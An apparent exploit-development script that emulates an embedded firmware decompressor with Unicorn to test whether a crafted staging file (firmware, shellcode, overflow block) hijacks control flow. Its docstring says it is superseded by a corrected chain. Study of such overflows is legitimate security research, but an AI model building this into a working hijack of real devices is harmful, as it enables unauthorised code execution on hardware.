#!/usr/bin/env python3
"""Run the assembled staging file through `0x54d40` with the slot as device.

SUPERSEDED (2026-11-30): this file assumes the decompressor writes its output
*back into the slot*.  That is wrong — `0x545b8` passes `*0x2007ad60` (NVMS
partition 8, the resource partition) as the write device.  The model is kept
only because it produced the first slot-resident hijack; `poc_full.py` and
`stage.S` are the corrected chain, where the decompressed output goes to the
resource partition and the shellcode copies the raw image to slot offset 0.

Unlike `poc_chain.py`, this models `D3` having already written the whole
staging file into the inactive slot, so the decompressor reads *from the
slot* and writes its output back to the same slot, 9 bytes behind the read
pointer.  A bytearray stands in for the QSPI partition.

The assembly is `stage82.py`: firmware blocks, a shellcode block, then the
overflow block.  Success means the firmware bytes are still at slot offset 0,
the shellcode block is present, and control returns into it (markers).

Usage:
    python3 poc_stage.py stage82.bin 0x16400000 [payload.bin]
"""

from __future__ import annotations

import struct
import sys

from unicorn import UC_HOOK_CODE
from unicorn.arm_const import (
    UC_ARM_REG_LR,
    UC_ARM_REG_PC,
    UC_ARM_REG_R0,
    UC_ARM_REG_R1,
    UC_ARM_REG_R2,
    UC_ARM_REG_R3,
    UC_ARM_REG_SP,
)

sys.path.insert(0, "../2026-11-29-offline-emulation")
from probe import Machine, SRAM_TOP  # noqa: E402

MARKER_A = 0x2000_0100
MARKER_B = 0x2000_0104
TRAP = 0x0FF0_0000


def main(argv: list[str]) -> int:
    path = argv[1] if len(argv) > 1 else "stage82.bin"
    slot_base = int(argv[2], 0) if len(argv) > 2 else 0x1640_0000
    payload_path = argv[3] if len(argv) > 3 else "/tmp/opencode/payload.bin"
    staging = open(path, "rb").read()
    payload = open(payload_path, "rb").read()

    m = Machine(payload)
    uc = m.uc
    window = 0x40_0000
    uc.mem_map(slot_base, window)
    uc.mem_write(slot_base, staging)
    slot = bytearray(staging)  # authoritative partition contents

    reads: list[tuple[int, int]] = []
    writes: list[tuple[int, int]] = []

    def hook(uc, address, _size, _user):
        if address in (0xDE098, 0xDF258):
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0xE7ABC:
            off = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            chunk = bytes(slot[off:off + length])
            chunk += bytes(length - len(chunk))
            uc.mem_write(buf, chunk)
            reads.append((off, length))
            uc.reg_write(UC_ARM_REG_R0, length)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))
        elif address == 0x52628:
            off = uc.reg_read(UC_ARM_REG_R1)
            buf = uc.reg_read(UC_ARM_REG_R2)
            length = uc.reg_read(UC_ARM_REG_R3)
            data = bytes(uc.mem_read(buf, length))
            if off + length <= len(slot):
                slot[off:off + length] = data
                uc.mem_write(slot_base + off, data)
                writes.append((off, length))
            uc.reg_write(UC_ARM_REG_R0, 1)
            uc.reg_write(UC_ARM_REG_PC, uc.reg_read(UC_ARM_REG_LR))

    uc.hook_add(UC_HOOK_CODE, hook)

    sp = SRAM_TOP - 0x20
    uc.reg_write(UC_ARM_REG_SP, sp)
    for off in (0, 4, 0x58, 0x5C):
        uc.mem_write(sp + off, bytes(4))
    uc.reg_write(UC_ARM_REG_R0, 0x1111)
    uc.reg_write(UC_ARM_REG_R1, 0)
    uc.reg_write(UC_ARM_REG_R2, len(staging))
    uc.reg_write(UC_ARM_REG_R3, 0x2222)
    uc.reg_write(UC_ARM_REG_LR, TRAP | 1)

    error = None
    try:
        uc.emu_start(0x54D40 | 1, 0, count=40_000_000)
    except Exception as exc:  # noqa: BLE001
        error = exc

    a = struct.unpack("<I", bytes(uc.mem_read(MARKER_A, 4)))[0]
    b = struct.unpack("<I", bytes(uc.mem_read(MARKER_B, 4)))[0]
    pc = uc.reg_read(UC_ARM_REG_PC)
    print(f"staging: {len(staging)} bytes at 0x{slot_base:08x}")
    print(f"reads: {len(reads)}, writes: {len(writes)}")
    print(f"last read: offset 0x{reads[-1][0]:x}, len 0x{reads[-1][1]:x}"
          if reads else "no reads")
    print(f"slot[0:4] = {slot[:4].hex()} (fw starts {staging[:4].hex()})")
    print(f"final pc = 0x{pc:08x}" + (f" ({error})" if error else ""))
    print(f"markers: 0x{a:08x} 0x{b:08x}")

    fw_path = argv[4] if len(argv) > 4 else ""
    fw_ok = True
    if fw_path:
        fw = open(fw_path, "rb").read()
        fw_ok = bytes(slot[:len(fw)]) == fw
        print(f"firmware in slot: {'yes' if fw_ok else 'NO'}")
    ok = fw_ok and a == 0xDEADBEEF and b == 0x42
    print("staged install:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
